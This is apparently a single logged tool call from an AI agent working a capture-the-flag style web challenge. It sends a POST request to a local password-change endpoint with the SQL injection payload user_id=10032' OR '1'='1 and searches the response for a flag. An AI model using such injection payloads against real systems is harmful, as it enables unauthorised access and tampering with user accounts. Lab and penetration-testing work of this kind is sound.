# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 用正确密码test配合注入user_id提交修改密码请求，验证写入逻辑是否触发SQL执行

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 对比响应是否包含success/changed/flag或错误信息差异","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"keyword":"flag","method":"POST","post-params":"username=test\u0026user_id=10032' OR '1'='1\u0026password=test","redirect-times":0,"regexp-match":"(flag\\{|success|changed|updated|error|SQL|Welcome|Incorrect)","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32804/password/test"},"human_readable_thought":"用正确密码test配合注入user_id提交修改密码请求，验证写入逻辑是否触发SQL执行","identifier":"sqli_password_change_correct_pwd","next_movements":[{"id":"try_password_change_sqli","op":"done"}]}
```

